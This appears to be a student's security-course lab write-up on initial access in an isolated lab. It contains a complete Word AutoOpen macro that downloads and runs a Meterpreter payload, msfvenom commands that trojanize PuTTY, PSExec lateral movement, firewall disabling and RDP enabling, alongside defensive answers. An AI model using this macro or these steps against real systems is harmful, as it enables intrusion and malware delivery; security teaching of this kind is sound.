# SEC335: Initial Access and Execution Techniques - Phishing, Backdooring, and Lateral Movement
 
## Lab Environment Setup
 
Document your environment before starting the tasks (Windows 10 VM on Proxmox, champuser/admin access, Kali/attack VM with Metasploit, network connectivity between the two).
 
```bash
ping 10.0.17.53
ping 10.0.17.37
```
 
<img width="413" height="98" alt="image" src="https://github.com/user-attachments/assets/c80377bf-30fc-4707-9a73-cb8ec5970d48" />

<img width="414" height="123" alt="image" src="https://github.com/user-attachments/assets/6fb62c91-7ed7-431f-8233-f5ce05050b25" />

```bash
msfconsole -v
```
 
<img width="193" height="43" alt="image" src="https://github.com/user-attachments/assets/e9773b88-c2f2-4b3f-b3ed-3a96d5211d16" />

Confirm Microsoft Word was installed successfully on the Windows 10 host as champuser.
 
<img width="905" height="699" alt="image" src="https://github.com/user-attachments/assets/558bf06f-c878-4742-af41-7c84e219e53c" />
 
---
 
## Task 1: Macro Creation and Delivery (25 pts)
 
**Objective:** Create a malicious macro in Microsoft Word that downloads and executes a payload from your Metasploit handler.
 
**MITRE ATT&CK Technique ID:** T1059.005 (Command and Scripting Interpreter: Visual Basic) — the macro itself; related: T1566 (Phishing, the delivery vector) and T1204 (User Execution, opening the doc/enabling content)
 
### Open Word and create the AutoOpen macro
 
Navigate to View > Macros > View Macros, enter `AutoOpen` as the Macro Name, and click Create.
 
<img width="880" height="448" alt="image" src="https://github.com/user-attachments/assets/ac27e0a6-dcbd-4c06-a83f-8437b15aff73" />
 
### Paste and configure the macro code
 
Paste the provided macro code into the VBA editor and replace `YOUR_ACTUAL_IP` (and `PORT`) with your attack VM's IP and listener port.
 
```vba
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.37:8000/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------
 
    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub
 
ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```
 
<img width="502" height="402" alt="image" src="https://github.com/user-attachments/assets/092a38d1-57c7-48ad-b12b-9eb8bfc985e2" />

**Video (required deliverable #1 — VBA editor with your macro code being pasted):**
<!-- paste video embed/link here -->
 
### Generate the payload and serve it over HTTP
 
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<10.0.17.37> LPORT=<6000> -f exe -o RAT.exe
python3 -m http.server 8000 
```
 
<img width="434" height="239" alt="image" src="https://github.com/user-attachments/assets/5c9bb1c4-1c57-43be-9a6d-dfeb90e81599" />
<img width="292" height="92" alt="image" src="https://github.com/user-attachments/assets/30de31e5-d382-4103-b089-93db42d52ae2" />

### Set up the Metasploit listener
 
```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.17.37
set LPORT 6000
run
```
 
<img width="410" height="118" alt="image" src="https://github.com/user-attachments/assets/b10c2871-6bea-4d81-acae-f5647c9f9f37" />
 
Click the Play button in the VBA editor to run `AutoOpen`.
 
```bash
# TODO: confirm the GET request for RAT.exe in the http.server log,
# and confirm launcher.exe landed in the Windows 10 user's Documents folder
```

<img width="" height="" alt="image" src="" />
>TODO: caption (macro executing and the download occurring — required deliverable #2)

**Video (required deliverable #2 — macro executing and the download occurring):**
<!-- paste video embed/link here -->
 
### Verify the Meterpreter session
 
```bash
sessions -l
sessions -i <SESSION_ID>
```
<img width="" height="" alt="image" src="" />
>TODO: caption (Meterpreter session established — required deliverable #3)

**Video (required deliverable #3 — Meterpreter session being established in Metasploit):**
<!-- paste video embed/link here -->
 
### Explanation: How this macro achieves code execution
 
`AutoOpen` is a reserved VBA macro name that Word invokes automatically the moment the document is opened and macros are enabled, no further user interaction is required. Once triggered, the macro uses the `MSXML2.XMLHTTP` object to issue an HTTP GET request to the attacker's server and pull down the payload as raw bytes. Because HTTP responses arrive as text by default, the macro switches to an `ADODB.Stream` object in binary mode (`Type = 1`) to correctly write those bytes to disk as a valid `.exe` (`launcher.exe`) in the user's Documents folder — a plain file write would corrupt the binary. Finally, `WScript.Shell.Run` spawns the saved executable in a hidden window (`0` for window style), handing off execution to the downloaded payload, which in this lab is a Meterpreter stager that calls back to the attacker's listener. The whole chain — trigger, download, save, execute — happens within seconds of the document being opened, with no separate click required from the victim.
 
### Kill session and restart listener
 
```bash
sessions -K
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ATTACK_VM_IP>
set LPORT <PORT>
run
```
<img width="325" height="121" alt="image" src="https://github.com/user-attachments/assets/aa4222a9-bb0f-4c97-8b20-e4bd514fcd26" />

### Questions to Answer
 
1. Why is the "AutoOpen" macro name significant?

`AutoOpen` is one of the reserved Word macro names that the application recognizes and executes automatically on document open. Any other macro name would sit until the user manually ran it, which would never happens in a real phishing scenario. Naming it `AutoOpen` is what turns "open an attachment" into "run code," collapsing the required victim interaction down to opening the file and clicking "Enable Content."

2. What defensive measures can organizations implement to block macro-based attacks?

Disable macros from the internet by default via Group Policy, restrict execution to macros signed by a trusted certificate, filter macro enabled attachments at the email gateway, and run regular phishing-awareness training so users are less likely to enable content on an unexpected document.

---
 
## Task 2: Backdoor an Executable (25 pts)
 
**Objective:** Embed a Meterpreter payload into a legitimate Windows executable using msfvenom while preserving its original functionality.
 
**MITRE ATT&CK Technique ID:** T1195.002 (Supply Chain Compromise: Compromise Software Supply Chain) — primary; related: T1036 (Masquerading, the backdoored file presents as the legitimate app)
 
### Download a legitimate executable
 
Identify the legitimate Windows program you will backdoor (e.g., PuTTY, WinSCP).
 
I will be using PuTTY for this task, specifically the binary downloaded [here](https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe)
 

### Backdoor the executable with msfvenom
 
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ATTACK_VM_IP> LPORT=<PORT> \
  -x <PATH_TO_ORIGINAL_EXE> -k -f exe -o <BACKDOORED_EXE_NAME>.exe
```
<img width="473" height="163" alt="image" src="https://github.com/user-attachments/assets/b7f89876-849e-4c19-b1ba-6f0af985e194" />

>TODO: caption (msfvenom commands used to embed the payload — required deliverable #1)
>(`-x` specifies the legitimate template exe, `-k` keeps its original functionality intact by running the payload in a separate thread)

```
# flags to know
-x - use the real putty.exe as the template
-k - keeps the original execution untouched to not disturb operability
-o - output the backdoored binary
```

**Video (required deliverable #1 — the Metasploit commands used to embed the payload):**
<!-- paste video embed/link here -->
 
### Set up the Metasploit listener
 
```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ATTACK_VM_IP>
set LPORT <PORT>
run
```

<img width="459" height="209" alt="image" src="https://github.com/user-attachments/assets/80ad9d99-8434-439a-bbf5-bcbfc0d0aa93" />

### Transfer the backdoored exe to the windows VM

```
python3 -m http.server 8000
```

### Execute the backdoored program and verify the session
 
```bash
sessions -l
sessions -i <SESSION_ID>
getuid
```
<img width="459" height="311" alt="image" src="https://github.com/user-attachments/assets/819087a3-acf8-46cc-b11a-fbe244b07ead" />
>TODO: caption (Meterpreter session established when executing the backdoored program — required deliverable #2)

**Video (required deliverable #2 — the Meterpreter session being established when executing the backdoored program):**
<!-- paste video embed/link here -->
 
### Verify original functionality still works
 
Demonstrate the backdoored application still performs its normal function (e.g., PuTTY still connects to an SSH server).
 
<img width="422" height="409" alt="image" src="https://github.com/user-attachments/assets/2064e991-14df-4575-b09e-1829e5a86162" />
>TODO: caption (original program still functions correctly — required deliverable #3)

**Video (required deliverable #3 — the original program still functions correctly):**
<!-- paste video embed/link here -->
 
### Explanation: How this technique achieves persistence and evasion
 
`msfvenom`'s `-x` flag wraps the Meterpreter payload around a legitimate template executable, and `-k` ("keep") launches that payload on its own thread separate from the original program's main execution path. The result is a single file that, when run, does two things at once: it executes the real application exactly as the user expects, and it silently spawns a reverse connection back to the attacker's listener in the background. This is evasive because there's no separate suspicious file for the user to notice. The malicious functionality rides inside software the user already trusts and runs. It's not "persistence" in the sense of surviving reboot on its own (that would require an additional mechanism like a scheduled task or registry Run key), but every time the user launches the trojanized app, the attacker gets a fresh opportunity for a callback, which is functionally similar to persistence as long as the user keeps using that program.
 
### Kill session and restart listener
 
```bash
sessions -K
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ATTACK_VM_IP>
set LPORT <PORT>
run
```
<img width="" height="" alt="image" src="" />

### Questions to Answer
 
1. Why is it difficult for antivirus software to detect backdoored executables?
   Traditional AV relies heavily on signature matching against known-bad file hashes and byte patterns. Because `msfvenom` can regenerate a payload with a different template, encoder, or padding on every build, the resulting file's hash and much of its byte content are unique each time, so static signatures trained on previous samples don't match. The payload also executes inside an otherwise legitimate, digitally-plausible-looking binary, which can pass casual heuristic checks (valid PE structure, recognizable icon/branding, functioning UI) that AV engines partly rely on. Detection improves with dynamic/behavioral EDR that watches for the process spawning a second thread that opens a network connection, but static file scanning alone is often insufficient.
2. How could an attacker distribute a backdoored executable at scale?
   Common vectors include hosting the trojanized file on a fake or typosquatted download site optimized to rank in search results (SEO poisoning), malvertising that redirects users to a malicious "download" link, compromising a legitimate software vendor's website or update/build server (a true supply-chain compromise), seeding it on torrent/warez sites as "cracked" software, or mass-emailing it as a phishing attachment or link.
3. What is the risk of using unsigned or unverified software from third-party sources?
   There's no cryptographic guarantee that the file came from the actual vendor or hasn't been modified in transit or at rest, so it could already be backdoored before the user ever downloads it. Unsigned software also defeats code-signing-based allow-listing and application control policies, won't reliably receive vendor security patches, and shifts all trust onto the download source itself, which may have no accountability if it turns out to be malicious or compromised.
---
 
## Task 3: Credential-Based Lateral Movement with PSExec (25 pts)
 
**Objective:** Use stolen champuser credentials with Metasploit's PSExec module to gain remote access, then enumerate the host with Meterpreter.
 
**MITRE ATT&CK Technique ID:** T1021.002 (Remote Services: SMB/Windows Admin Shares) — how PSExec-style tools move laterally over SMB; related: T1078 (Valid Accounts, the stolen champuser credentials)
 
### Lab Setup: Registry Key and Firewall
 
Add the required registry key on the Windows 10 VM to allow PSExec (non-admin token filtering bypass), then disable the Windows Firewall for this exercise.
 
```cmd
REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```
<img width="" height="" alt="image" src="" />
>TODO: caption (registry key added)
 
```cmd
netsh advfirewall set allprofiles state off
```
<img width="" height="" alt="image" src="" />
>TODO: caption (firewall disabled)
 
### Configure the PSExec module in Metasploit
 
```bash
msfconsole
use exploit/windows/smb/psexec
set RHOSTS <WINDOWS_10_VM_IP>
set SMBUser champuser
set SMBPass <CHAMPUSER_PASSWORD>
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST <ATTACK_VM_IP>
set LPORT <NON_DEFAULT_PORT>
show options
```
<img width="" height="" alt="image" src="" />
>TODO: caption (module configured, show options output)
 
### Execute the module and verify the session
 
```bash
run
getuid
```
<img width="" height="" alt="image" src="" />
>TODO: caption (PSExec module execution establishing the session — required video deliverable)

**Video (required deliverable — PSExec module execution establishing the session):**
<!-- paste video embed/link here -->
 
### Enumeration Commands (document each of the 9 below)
 
For each command: exact command run, screenshot/clip, and an explanation of what the output reveals to an attacker.
 
#### 1. ipconfig
```
ipconfig
```
<img width="" height="" alt="image" src="" />
This reveals the host's internal network configuration — IP address, subnet mask, default gateway, and DNS servers. It tells the attacker exactly which network segment the compromised host sits on and hints at what other internal IP ranges might be reachable for further lateral movement.
**Video clip:**
<!-- paste video embed/link here -->
 
#### 2. sysinfo
```
sysinfo
```
<img width="" height="" alt="image" src="" />

This reveals the OS name, build/version, architecture, and whether the host is domain-joined or standalone (workgroup). Knowing the patch level helps the attacker pick working exploits, and domain membership signals whether compromising this one host could be a stepping stone into a broader Active Directory environment.
**Video clip:**
<!-- paste video embed/link here -->
 
#### 3. ps
```
ps
```
<img width="" height="" alt="image" src="" />

This lists all running processes, which lets the attacker identify installed security software (AV/EDR) they need to evade, spot other logged-in users' processes, and find applications (browsers, credential managers, remote-access tools) that might be worth targeting next.

**Video clip:**
<!-- paste video embed/link here -->
 
#### 4. netstat -an
```
netstat -an
```
<img width="" height="" alt="image" src="" />

This shows all active and listening network connections on the host. It reveals other systems this machine regularly talks to (potential pivot targets) and any locally listening services that could be exploited or that indicate internal infrastructure (databases, file shares, management interfaces).

**Video clip:**
<!-- paste video embed/link here -->
 
#### 5. arp -a
```
arp -a
```
<img width="" height="" alt="image" src="" />

This lists the host's ARP cache — other devices on the same local subnet it has recently communicated with. It's a fast way to map nearby live hosts on the local network segment without generating a full port scan, which is quieter and less likely to trigger IDS alerts.

**Video clip:**
<!-- paste video embed/link here -->
 
#### 6. route (or: `route print` in a shell)
```
route
```
<img width="" height="" alt="image" src="" />

This shows the host's routing table, revealing additional network segments it can reach beyond its immediate subnet (VPN routes, secondary NICs, static routes to other VLANs). That's directly useful for planning where to pivot to next.

**Video clip:**
<!-- paste video embed/link here -->
 
#### 7. getprivs
```
getprivs
```
<img width="" height="" alt="image" src="" />

This lists the Windows privileges available to the current token (e.g., `SeDebugPrivilege`, `SeImpersonatePrivilege`). It tells the attacker whether the compromised account has enough rights to escalate privileges or perform sensitive actions without needing a separate privilege-escalation exploit.

**Video clip:**
<!-- paste video embed/link here -->
 
#### 8. run post/windows/gather/enum_logged_on_users
```
run post/windows/gather/enum_logged_on_users
```
<img width="" height="" alt="image" src="" />

This enumerates which user accounts are currently or recently logged onto the host. It helps the attacker identify higher-value targets (e.g., an admin account with an active session) worth targeting for credential theft or impersonation.

**Video clip:**
<!-- paste video embed/link here -->
 
#### 9. run post/windows/gather/enum_applications
```
run post/windows/gather/enum_applications
```
<img width="" height="" alt="image" src="" />

This lists installed applications on the host. It can reveal outdated or vulnerable software worth exploiting, remote-access or admin tools already present that the attacker could reuse ("living off the land"), and general clues about the host's role in the environment (e.g., database client software suggesting it talks to a backend server).

**Video clip:**
<!-- paste video embed/link here -->
 
### Screenshare Module
 
```bash
use post/windows/manage/screen_spy
set SESSION <SESSION_ID>
run
```
<img width="" height="" alt="image" src="" />

>TODO: caption (screenshare module showing the Windows 10 desktop — required video deliverable)

**Video (required deliverable — screenshare module showing the Windows 10 desktop):**
<!-- paste video embed/link here -->
 
### Questions to Answer
 
1. Why would you use reverse_https instead of reverse_tcp?
   `reverse_https` wraps the command-and-control traffic in TLS-encrypted HTTPS, which is one of the most common protocols on any network and blends in with ordinary web browsing. A raw `reverse_tcp` connection is plaintext and uses no standard application-layer protocol, making it far easier for network monitoring, IDS/IPS, and packet inspection to flag as anomalous. The encryption also hides the content of the C2 traffic from anyone doing basic packet capture analysis.
2. Why is using a non-default port important for operational security?
   Port 4444 is Metasploit's well-known default listener port, and it's specifically called out in threat-hunting playbooks, IDS signatures, and SOC detection rules as a strong indicator of Metasploit activity. Choosing an uncommon or web-traffic-adjacent port (like 443 or 8443) avoids that easy fingerprint and makes the traffic look more like legitimate outbound connections, improving the attacker's chances of staying undetected.
3. Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why?
   TODO — this depends on your actual output. As a guide: `netstat -an` and `arp -a` are usually the strongest picks for lateral movement specifically, since they directly point to *other reachable hosts*, whereas `sysinfo`/`ps`/`getprivs` are more about what you can do on *this* host. Pick whichever gave you the most concrete next-hop information in your own run and explain what it showed.
4. How does the getuid output confirm the stolen credential attack was successful?
   `getuid` reports the Windows account context the Meterpreter session is actually running as. Seeing it return `champuser` (the exact account whose credentials were supplied to the PSExec module's `SMBUser`/`SMBPass` options) confirms that authentication succeeded specifically because of those stolen credentials — not because of an unrelated vulnerability or an anonymous/SYSTEM-level exploit. It ties the session directly back to the credential-based attack path being demonstrated.
---
 
## Task 4: RDP as Initial Access (25 pts)
 
**Objective:** Enable RDP on the Windows 10 target and establish a graphical remote session using compromised (champuser) credentials.
 
**MITRE ATT&CK Technique ID:** T1021.001 (Remote Services: Remote Desktop Protocol) — related: T1078 (Valid Accounts, the compromised champuser credentials used to authenticate)
 
### Enable RDP on the Windows 10 VM
 
Enable Remote Desktop via System Properties, Group Policy, or the registry/firewall commands below.
 
```cmd
REG ADD "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=yes
```
<img width="" height="" alt="image" src="" />

>TODO: caption (RDP enabled in System Properties)
 
### Verify RDP is listening on port 3389
 
```cmd
netstat -an | findstr 3389
```
<img width="" height="" alt="image" src="" />

>TODO: caption
 
### Connect from the attack VM with xfreerdp3
 
```bash
xfreerdp3 /u:champuser /p:<CHAMPUSER_PASSWORD> /v:<WINDOWS_10_VM_IP> /cert:ignore
```
<img width="" height="" alt="image" src="" />
>TODO: caption (RDP client connection command through to desktop appearing — required video deliverable)
**Video (required deliverable — RDP client connection command from the attack VM through to the desktop appearing, with a brief exploration of the remote desktop to prove interactive access):**
<!-- paste video embed/link here -->
 
### Explore the remote desktop to confirm interactive access
 
<img width="" height="" alt="image" src="" />

>TODO: caption (brief exploration of remote desktop)
 
### Explanation: How RDP is used for initial access and lateral movement
 
Once an attacker has valid credentials — whether from phishing, credential dumps, brute forcing, or a prior compromise — RDP gives them a fully interactive, graphical session that looks identical to a legitimate remote administrator or employee logging in. Because RDP is a normal, widely-used business tool, connections often don't stand out the way a raw reverse shell would, especially if the source IP and account are already trusted or if the organization allows RDP broadly. Groups like Scattered Spider and LAPSUS$ have used exactly this pattern: obtain valid credentials through social engineering, then authenticate via RDP directly rather than relying on malware, which reduces the number of detectable artifacts an EDR product would otherwise catch. From there, the attacker has hands-on-keyboard access to browse files, run GUI tools, and move to other systems the account has access to, blending "legitimate remote work" with actual intrusion activity.
 
### Questions to Answer
 
1. How does an RDP session differ from a Meterpreter session in terms of attacker capabilities?
   RDP provides a full graphical desktop — mouse, keyboard, clipboard, GUI applications, file explorer — functionally identical to sitting at the machine, but it's harder to script or automate across many hosts and it creates a visible interactive logon session the legitimate user could notice. Meterpreter is a programmatic, memory-resident agent: no GUI is rendered to the attacker, but it's highly scriptable, supports automated post-exploitation modules, can run in the background without an interactive desktop session, and is generally easier to chain across multiple compromised hosts at once.
2. Why is RDP a preferred method for attackers who want to interact with a graphical environment?
   Some tasks are simply faster or only possible with a GUI — browsing an unfamiliar file structure, using GUI-only internal tools, interacting with visual dashboards, or navigating software that has no scriptable interface. RDP gives the attacker the exact same experience a legitimate user or admin has, without needing to translate every action into a command-line equivalent.
3. What network monitoring indicators would suggest unauthorized RDP access?
   Logons at unusual hours or from unfamiliar source IPs/geolocations, a spike in failed RDP authentication attempts (possible brute forcing), one account authenticating via RDP to many different hosts in a short window (a lateral-movement pattern), RDP connections immediately following another suspicious event like a phishing click, inbound port 3389 traffic from unexpected internal subnets or external addresses, and Windows Event ID 4624 logon type 10 (RemoteInteractive) entries tied to accounts that don't normally use RDP.
4. How can organizations restrict RDP access to reduce the attack surface?
   Disable RDP on hosts that don't need it; never expose RDP directly to the internet — require a VPN or RDP Gateway/jump host first; enforce Network Level Authentication (NLA); require multi-factor authentication for RDP logons; restrict allowed source IPs via firewall rules to known management ranges; enforce strong, unique passwords and account lockout policies; and actively monitor/alert on RDP logon events, especially for privileged accounts.
---
 
## Reflection
 
1. What did you like the most about this exercise?
   TODO
2. What did you like the least about this exercise?
   TODO
 
